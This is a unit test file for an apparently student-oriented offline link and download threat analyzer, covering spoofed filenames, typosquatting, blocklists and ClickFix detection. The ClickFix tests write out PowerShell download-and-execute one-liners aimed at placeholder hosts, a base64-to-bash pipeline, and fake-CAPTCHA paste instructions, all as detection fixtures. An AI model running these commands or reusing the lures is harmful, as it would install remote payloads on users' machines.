/* SafeLink Guardian v2 — Unit Tests for Core Offline Threat Analyzer
 * Run anytime with: node --test tests/analyzer.test.js
 */
'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const analyzer = require('../src/core/analyzer.js');
const threatList = require('../data/threat-lists.json');
const trustedData = require('../data/trusted-sources.json');

test('detects disguised double extensions (.pdf.exe)', () => {
  const res = analyzer.analyzeFilename('DBMS_Unit3_Notes.pdf.exe');
  assert.equal(res.doubleExtension, true);
  assert.ok(res.score >= 55, `expected score >= 55, got ${res.score}`);
  assert.equal(res.severity === 'high' || res.severity === 'critical', true);
});

test('detects Unicode RTLO spoofed filenames', () => {
  const res = analyzer.analyzeFilename('Notes_\u202Efdp.exe');
  assert.ok(res.reasons.some((r) => r.code === 'UNICODE_RTLO'));
  assert.ok(res.score >= 55);
});

test('allows normal PDF study notes', () => {
  const res = analyzer.analyzeFilename('Operating_Systems_Unit1.pdf');
  assert.equal(res.doubleExtension, false);
  assert.equal(res.score, 0);
  assert.equal(res.severity, 'safe');
});

test('flags bundled offline URLhaus threat list domains', () => {
  const res = analyzer.analyzeUrl('https://free-pdf-crack.example/download/fake-pdf-installer', { threatList, trustedData });
  assert.ok(res.reasons.some((r) => r.code === 'OFFLINE_BLOCKLIST_DOMAIN'));
  assert.ok(res.score >= 65);
  assert.equal(res.severity, 'critical');
});

test('flags shortened links shared in student groups', () => {
  const res = analyzer.analyzeUrl('https://bit.ly/free-lab-notes', { threatList, trustedData });
  assert.equal(res.isShortener, true);
  assert.ok(res.reasons.some((r) => r.code === 'URL_SHORTENER'));
  assert.ok(res.score >= 25);
});

test('detects homoglyph and brand-impersonation typosquatting', () => {
  const g = analyzer.analyzeUrl('https://g00gle.com/drive', { threatList, trustedData });
  assert.ok(g.reasons.some((r) => r.code === 'TYPOSQUATTING'), 'should detect g00gle.com');

  const n = analyzer.analyzeUrl('https://npte1-ac-in.free-notes.xyz/login', { threatList, trustedData });
  assert.ok(n.reasons.some((r) => r.code === 'TYPOSQUATTING'), 'should detect npte1-ac-in.free-notes.xyz');
});

test('marks authentic NPTEL, SWAYAM, and OpenStax URLs as trusted & safe', () => {
  for (const url of ['https://nptel.ac.in/courses', 'https://swayam.gov.in/', 'https://openstax.org/subjects']) {
    const res = analyzer.analyzeUrl(url, { threatList, trustedData });
    assert.equal(res.isTrusted, true);
    assert.equal(res.score, 0);
    assert.equal(res.severity, 'safe');
  }
});

test('detects ClickFix fake CAPTCHA and PowerShell clipboard payloads', () => {
  const page = 'Verify you are human: press Win+R, Ctrl+V, and press Enter to verify.';
  const clip = 'powershell.exe -w hidden -c "IEX (irm https://verify-human-captcha.invalid/x)"';
  const res = analyzer.analyzeClickFixText(page, clip);
  assert.equal(res.detected, true);
  assert.ok(res.score >= 70);
});

test('does not false-positive on normal benign page text', () => {
  const res = analyzer.analyzeClickFixText('Welcome to our DBMS lecture notes page. Download syllabus PDF.', '');
  assert.equal(res.detected, false);
  assert.equal(res.score, 0);
});

test('analyzeDownload detects MIME mismatch', () => {
  const res = analyzer.analyzeDownload({
    url: 'https://instant-notes-download.example/file.pdf',
    filename: 'file.pdf',
    mime: 'application/x-msdownload'
  }, { threatList, trustedData });
  assert.ok(res.reasons.some((r) => r.code === 'MIME_MISMATCH'));
  assert.ok(res.score >= 70);
});

test('parses offline URLhaus CSV import safely', () => {
  const csv = '# URLhaus CSV\n"1","2026-01-01","http://bad-demo.invalid/a.exe","online"';
  const parsed = analyzer.parseUrlhausImport(csv);
  assert.equal(parsed.domains.length, 1);
  assert.equal(parsed.domains[0].domain, 'bad-demo.invalid');
});

test('unwraps blob: URLs to inspect true origin', () => {
  const res = analyzer.analyzeUrl('blob:https://free-pdf-crack.example/1234-5678', { threatList, trustedData });
  assert.ok(res.reasons.some((r) => r.code === 'OFFLINE_BLOCKLIST_DOMAIN'));
  assert.equal(res.host, 'free-pdf-crack.example');
});

test('catches space-before-dot disguised extensions (notes.pdf .exe)', () => {
  const res = analyzer.analyzeFilename('notes.pdf .exe');
  assert.equal(res.doubleExtension, true);
  assert.ok(res.reasons.some((r) => r.code === 'SPACE_BEFORE_EXT'));
  assert.ok(res.score >= 70);
});

test('avoids false positives on cython.org, gitlab.com, and mygoogle.com', () => {
  for (const url of ['https://cython.org/', 'https://gitlab.com/user/repo', 'https://mygoogle.com/']) {
    const res = analyzer.analyzeUrl(url, { threatList, trustedData });
    assert.ok(!res.reasons.some((r) => r.code === 'TYPOSQUATTING'), `false positive on ${url}`);
  }
});

test('uses softer warning for private college LAN IP portals', () => {
  const res = analyzer.analyzeUrl('http://192.168.1.50/moodle', { threatList, trustedData });
  assert.ok(!res.reasons.some((r) => r.code === 'RAW_IP_HOST'));
  assert.ok(res.score <= 10);
});

test('inspectFileBytes catches PE executable disguised as .pdf', () => {
  const fakePdf = new Uint8Array([0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
  const res = analyzer.inspectFileBytes(fakePdf, 'Lecture_Notes.pdf');
  assert.equal(res.mismatch, true);
  assert.ok(res.score >= 75);
});

test('inspectFileBytes accepts authentic %PDF- header', () => {
  const realPdf = new Uint8Array([0x25, 0x50, 0x44, 0x46, 0x2D, 0x31, 0x2E, 0x37]);
  const res = analyzer.inspectFileBytes(realPdf, 'Lecture_Notes.pdf');
  assert.equal(res.mismatch, false);
  assert.equal(res.score, 0);
});

test('buildDomainIndex matches subdomains in O(1)', () => {
  const idx = analyzer.buildDomainIndex(['evil-demo.invalid']);
  assert.ok(analyzer.lookupDomainInIndex('cdn.sub.evil-demo.invalid', idx));
  assert.equal(analyzer.lookupDomainInIndex('not-evil-demo.invalid', idx), null);
});

// ---- Expanded backend coverage ----

test('bundled threat list is large and well-formed', () => {
  assert.ok(threatList.maliciousDomains.length >= 10000, 'expected a large bundled feed');
  const idx = analyzer.buildDomainIndex(threatList.maliciousDomains);
  assert.ok(idx.size >= 10000);
  // demo entries still match
  const demo = analyzer.analyzeUrl('https://free-pdf-crack.example/setup', { threatList, trustedData });
  assert.ok(demo.reasons.some((r) => r.code === 'OFFLINE_BLOCKLIST_DOMAIN'));
});

test('a real feed domain is blocked by the bundled list', () => {
  const sample = threatList.maliciousDomains.find((e) => typeof e === 'string' && /[a-z]/.test(e) && !e.endsWith('.onion'));
  const res = analyzer.analyzeUrl(`https://${sample}/payload.exe`, { threatList, trustedData });
  assert.ok(res.reasons.some((r) => r.code === 'OFFLINE_BLOCKLIST_DOMAIN'), `expected ${sample} to be blocked`);
});

test('no private/LAN addresses or protected domains are in the bundled list', () => {
  const priv = /^(10\.|127\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|169\.254\.)/;
  const protectedSet = new Set(trustedData.protectedDomains);
  for (const e of threatList.maliciousDomains) {
    const d = typeof e === 'string' ? e : e.domain;
    assert.ok(!(/^(\d{1,3}\.){3}\d{1,3}$/.test(d) && priv.test(d)), `private IP in list: ${d}`);
    assert.ok(!protectedSet.has(d), `protected domain in list: ${d}`);
  }
});

test('well-known legitimate sites are not flagged (false-positive guard)', () => {
  const sites = ['google.com','youtube.com','github.com','gitlab.com','stackoverflow.com','wikipedia.org','python.org','nodejs.org','npmjs.com','pypi.org',
    'microsoft.com','office.com','live.com','outlook.com','apple.com','amazon.in','flipkart.com','whatsapp.com','web.whatsapp.com','telegram.org','instagram.com',
    'facebook.com','linkedin.com','reddit.com','netflix.com','spotify.com','zoom.us','nptel.ac.in','swayam.gov.in','ndl.iitkgp.ac.in','openstax.org','ocw.mit.edu',
    'arxiv.org','coursera.org','edx.org','khanacademy.org','geeksforgeeks.org','w3schools.com','freecodecamp.org','developer.mozilla.org','docs.python.org',
    'code.visualstudio.com','jetbrains.com','docker.com','kaggle.com','leetcode.com','codechef.com','codeforces.com','hackerrank.com','notion.so','figma.com',
    'cloudflare.com','mozilla.org','ubuntu.com','canva.com','drive.google.com','paypal.com','phonepe.com','irctc.co.in','sbi.co.in','ugc.gov.in','aicte-india.org',
    'cython.org','pypy.org','bitbucket.org','medium.com','quora.com','dev.to','replit.com','vercel.com','netlify.com','heroku.com','overleaf.com','zoom.com','slack.com','trello.com'];
  for (const host of sites) {
    const res = analyzer.analyzeUrl(`https://${host}/`, { threatList, trustedData });
    assert.ok(res.score < 20, `false positive on ${host}: ${res.score} ${res.reasons.map((r) => r.code).join(',')}`);
  }
});

test('real lookalikes of expanded protected domains are still caught', () => {
  for (const host of ['whatsap.com', 'instagrarn.com', 'g00gle.com', 'paypa1.com', 'flipkarts.com', 'githup.com']) {
    const res = analyzer.analyzeUrl(`https://${host}/`, { threatList, trustedData });
    assert.ok(res.reasons.some((r) => r.code === 'TYPOSQUATTING'), `missed lookalike ${host}`);
  }
});

test('expanded ClickFix patterns catch new lures and commands', () => {
  const lure = analyzer.analyzeClickFixText('Verify you are human: press Win+X, then paste it into PowerShell', 'powershell -nop -w hidden -c "iex (iwr http://x.invalid/a)"');
  assert.ok(lure.score >= 70, `expected high score, got ${lure.score}`);
  const mac = analyzer.analyzeClickFixText('Open Terminal and paste the command', 'echo ZWNobyBoaQ== | base64 -d | bash');
  assert.ok(mac.score >= 45, `expected macOS pipeline flagged, got ${mac.score}`);
  const benign = analyzer.analyzeClickFixText('Copy this recipe for dinner', 'Boil 200g pasta for 9 minutes');
  assert.ok(benign.score < 20);
});

test('more dangerous extensions and LNK/RAR headers are recognised', () => {
  assert.equal(analyzer.analyzeFilename('Setup.msix').extension, 'msix');
  assert.ok(analyzer.analyzeFilename('Notes.xll').score > 0);
  const lnk = analyzer.inspectFileBytes(new Uint8Array([0x4C,0,0,0,0x01,0x14,0x02,0]), 'Resume.pdf');
  assert.equal(lnk.mismatch, true);
  const rar = analyzer.inspectFileBytes(new Uint8Array([0x52,0x61,0x72,0x21,0x1A,0x07,0,0]), 'Notes.pdf');
  assert.equal(rar.mismatch, true);
});

test('more URL shorteners are flagged', () => {
  for (const host of ['t.ly', 'ouo.io', 'linkvertise.com']) {
    const res = analyzer.analyzeUrl(`https://${host}/abc`, { threatList, trustedData });
    assert.ok(res.reasons.some((r) => r.code === 'URL_SHORTENER'), `missed ${host}`);
  }
});
